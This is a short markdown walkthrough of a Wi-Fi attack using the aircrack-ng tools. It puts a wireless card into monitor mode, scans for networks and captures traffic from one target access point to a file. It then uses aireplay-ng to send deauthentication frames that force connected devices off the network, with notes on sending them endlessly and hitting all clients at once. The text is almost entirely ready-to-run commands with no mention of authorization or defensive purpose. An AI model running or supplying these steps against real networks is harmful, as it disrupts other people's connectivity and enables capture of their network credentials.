## Steps

```sh
iwconfig

# start monitor mode
sudo airmon-ng start wlan0

# list all network
sudo airodump-ng wlan0mon

# wlan0 is always renamed to wlan0mon in my case by the start command

# find target BSSID from list, copy it, then run:

sudo airodump-ng -c6 -w MyTarget -d BE:FB:E4:24:69:7B wlan0mon

# sudo airodump-ng -c{target_network_channel} -w {output_file_prefix} -d {target_network_BSSID} wlan0mon

# note: the command above creates files at the current directory. you may want to choose where you run it.

# then, you'll see the network only, wait for STATION appears.
# if nothing appears in the STATION, no devices are connected to the network
# but if you find one, grab the value for STATION column (MAC address):

sudo aireplay-ng --deauth 10 -a BE:FB:E4:24:69:7B -c 86:40:CB:D5:FA:30 wlan0mon

# sudo aireplay-ng --deauth {number of deauthentication frames to send: how many times to attempt} -a {target_network_BSSID} -c {target_device_id} wlan0mon
```
- --deauth 0: Sends infinite deauthentication frames.
- -a: Specifies the MAC address of the target access point.
- -c: Specifies the MAC address of the client (optional; if omitted, all connected clients will be targeted).
- wlan0mon: The wireless interface in monitor mode.

If you run without specifying the client MAC address (-c), deauth applies to all clients.